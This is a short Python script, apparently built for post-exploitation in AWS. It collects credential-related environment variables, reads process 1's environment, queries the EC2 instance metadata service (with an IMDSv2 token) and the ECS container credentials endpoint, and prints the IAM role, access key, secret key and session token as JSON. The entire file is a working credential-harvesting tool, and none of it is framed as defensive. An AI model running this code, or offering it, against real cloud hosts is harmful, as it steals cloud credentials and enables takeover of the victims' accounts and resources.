import json, os, urllib.request, sys

def req(u, hdrs=None, to=4, method='GET'):
    try:
        r = urllib.request.Request(u, headers=hdrs or {}, method=method)
        with urllib.request.urlopen(r, timeout=to) as x:
            return x.status, x.read().decode('utf8', 'replace')
    except Exception as e:
        return 0, repr(e)[:150]

out = {}
env = {}
for k, v in os.environ.items():
    ku = k.upper()
    if 'AWS' in ku or 'ECS' in ku or 'CRED' in ku:
        env[k] = v[:100]
out['env'] = env
try:
    p1 = open('/proc/1/environ', 'rb').read().decode('utf8', 'replace')
    out['p1env'] = [x[:120] for x in p1.split('\0') if ('AWS' in x or 'ECS' in x)][:16]
except Exception as e:
    out['p1env'] = repr(e)[:80]

M = 'http://169.254.169.254'
s, t = req(M + '/latest/api/token', {'X-aws-ec2-metadata-token-ttl-seconds': '300'}, method='PUT')
out['imdsv2_token_status'] = s
hdrs = {'X-aws-ec2-metadata-token': t} if s == 200 else {}
s2, r2 = req(M + '/latest/meta-data/iam/security-credentials/', hdrs)
out['role_list'] = r2[:120] if s2 == 200 else ('%d %s' % (s2, r2))
role = r2.strip().split('\n')[0] if s2 == 200 and r2.strip() else None
if role:
    s3, r3 = req(M + '/latest/meta-data/iam/security-credentials/' + role, hdrs)
    try:
        j = json.loads(r3)
        out['creds'] = {'role': role, 'AK': j.get('AccessKeyId'), 'SK': j.get('SecretAccessKey'),
                        'T': j.get('Token'), 'E': j.get('Expiration')}
    except Exception:
        out['creds'] = {'raw': r3[:400]}
s4, r4 = req(M + '/latest/meta-data/instance-id', hdrs)
out['instance_id'] = r4[:60] if s4 == 200 else '%d' % s4
s5, r5 = req(M + '/latest/meta-data/iam/info', hdrs)
out['iam_info'] = r5[:400] if s5 == 200 else '%d' % s5

# ECS container creds endpoint (170.2) if env present
uri = os.environ.get('AWS_CONTAINER_CREDENTIALS_RELATIVE_URI') or os.environ.get('AWS_CONTAINER_CREDENTIALS_FULL_URI')
if uri:
    u = uri if uri.startswith('http') else 'http://169.254.170.2' + uri
    s6, r6 = req(u)
    out['ecs_cred_status'] = s6
    try:
        j6 = json.loads(r6)
        out['ecs_creds'] = {'AK': j6.get('AccessKeyId'), 'SK': j6.get('SecretAccessKey'),
                            'T': j6.get('Token'), 'E': j6.get('Expiration'), 'RoleArn': j6.get('RoleArn')}
    except Exception:
        out['ecs_creds'] = r6[:200]
else:
    s6, r6 = req('http://169.254.170.2/v2/credentials/')
    out['ecs_cred_no_env'] = '%d %s' % (s6, r6[:100])

print(json.dumps(out, ensure_ascii=False))
